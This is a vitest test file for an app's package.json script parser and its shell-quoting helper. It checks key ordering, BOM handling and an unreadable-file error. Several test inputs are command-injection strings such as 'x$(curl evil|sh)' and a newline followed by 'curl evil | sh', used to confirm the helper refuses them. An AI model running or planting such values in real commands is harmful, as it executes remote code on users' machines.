import { chmod, mkdir, mkdtemp, rm, writeFile } from 'fs/promises'
import { tmpdir } from 'os'
import { join } from 'path'
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest'
import { getPackageScripts, parsePackageScripts } from '../src/main/package-scripts'
import { scriptCommandLine } from '../src/shared/scripts'

vi.mock('../src/main/git/sync', () => ({
  verifyRepository: vi.fn(async () => {})
}))

describe('scriptCommandLine — inert quoting only', () => {
  it('refuses to quote a name that double quotes cannot neutralize', () => {
    const dangerous = [
      'x$(curl evil|sh)',
      'y`id`',
      'z$HOME',
      'w%PATH%',
      'v!history',
      'u"injected"',
      "t'injected",
      's\\escape'
    ]
    for (const name of dangerous) {
      expect(scriptCommandLine({ manager: 'npm' }, name)).toBeNull()
    }
  })

  it('refuses a name carrying a control character (newline in a live shell)', () => {
    // A raw LF typed into the pty acts as Enter mid-line, so the continuation
    // runs as a fresh shell line. Control chars must drop the ▶ like every
    // other unquotable shape.
    expect(scriptCommandLine({ manager: 'npm' }, 'x\ncurl evil | sh')).toBeNull()
    expect(scriptCommandLine({ manager: 'npm' }, 'dev\tserver')).toBeNull()
    expect(scriptCommandLine({ manager: 'npm' }, 'nul\0byte')).toBeNull()
    expect(scriptCommandLine({ manager: 'npm' }, 'del\x7f')).toBeNull()
  })

  it('still quotes (not refuses) names that are merely spaced or braced', () => {
    expect(scriptCommandLine({ manager: 'npm' }, 'build: win')).toBe('npm run "build: win"')
    expect(scriptCommandLine({ manager: 'npm' }, 'dev; server')).toBe('npm run "dev; server"')
    expect(scriptCommandLine({ manager: 'npm' }, 'smoke-test_2')).toBe('npm run smoke-test_2')
    expect(scriptCommandLine({ manager: 'npm' }, '--help')).toBe('npm run -- --help')
    expect(scriptCommandLine({ manager: 'npm' }, 'ok\ncalc')).toBeNull()
  })
})

describe('parsePackageScripts — the fixed seams', () => {
  it('tolerates a UTF-8 BOM exactly like npm does', () => {
    const plain = parsePackageScripts('{"scripts":{"dev":"vite"}}')
    const bom = parsePackageScripts('\uFEFF{"scripts":{"dev":"vite"}}')
    expect(bom).toEqual(plain)
    expect(bom.scripts).toEqual([{ name: 'dev', command: 'vite' }])
  })

  it('keeps file order even when an integer-like key hoists in JS', () => {
    const json = '{"scripts":{"dev":"a","2":"b","build":"c"}}'
    const parsed = parsePackageScripts(json)
    expect(parsed.scripts.map(s => s.name)).toEqual(['dev', '2', 'build'])
  })

  it('recovers file order at key positions, not raw substring matches', () => {
    // A script named "name" that also appears as a top-level key BEFORE
    // scripts: the old indexOf matched the top-level "name" and sorted it
    // first. The key-position walk must match only inside the scripts object.
    const collision = parsePackageScripts('{"name":"x","scripts":{"dev":"a","name":"b"}}')
    expect(collision.scripts.map(s => s.name)).toEqual(['dev', 'name'])

    // A script literally named "scripts": the old needle matched the
    // "scripts" key itself.
    const selfNamed = parsePackageScripts('{"scripts":{"scripts":"a","dev":"b"}}')
    expect(selfNamed.scripts.map(s => s.name)).toEqual(['scripts', 'dev'])

    // A key named like a value string elsewhere in the file must still match
    // at the KEY position only, not inside a dependency value.
    const decoy = parsePackageScripts('{"dependencies":{"dev":"^1.0.0"},"scripts":{"dev":"a","build":"b"}}')
    expect(decoy.scripts.map(s => s.name)).toEqual(['dev', 'build'])
  })

  it('finds a key whose name contains quote characters', () => {
    // Raw text: {"scripts":{"\"a\"":"x","a":"y"}} — the first key's name is
    // the three characters "a" wrapped in literal quote marks. The old
    // needle never matched, so it fell to MAX_SAFE_INTEGER and sorted last.
    // JSON.stringify(key) escapes the name like the source text does.
    const raw = '{"scripts":{"' + '\\"a\\"' + '":"x","a":"y"}}'
    const parsed = parsePackageScripts(raw)
    expect(parsed.error).toBeNull()
    expect(parsed.scripts.map(s => s.name)).toEqual(['"a"', 'a'])
  })
})

describe('getPackageScripts — unreadable is not absent', () => {
  let root: string

  beforeAll(async () => {
    root = await mkdtemp(join(tmpdir(), 'aspen-scripts-fix-'))
  })
  afterAll(async () => {
    await chmod(join(root, 'locked', 'package.json'), 0o644).catch(() => undefined)
    await rm(root, { recursive: true, force: true })
  })

  it.skipIf(process.platform === 'win32')(
    'reports an EACCES package.json instead of pretending it is absent',
    async () => {
    const dir = join(root, 'locked')
    await mkdir(dir, { recursive: true })
    await writeFile(join(dir, 'package.json'), '{"scripts":{"dev":"vite"}}', 'utf8')
    await chmod(join(dir, 'package.json'), 0o000)
    try {
      const result = await getPackageScripts(dir)
      expect(result.scripts).toEqual([])
      expect(result.error).toMatch(/Could not read package\.json/)
    } finally {
      await chmod(join(dir, 'package.json'), 0o644)
    }
  })
})
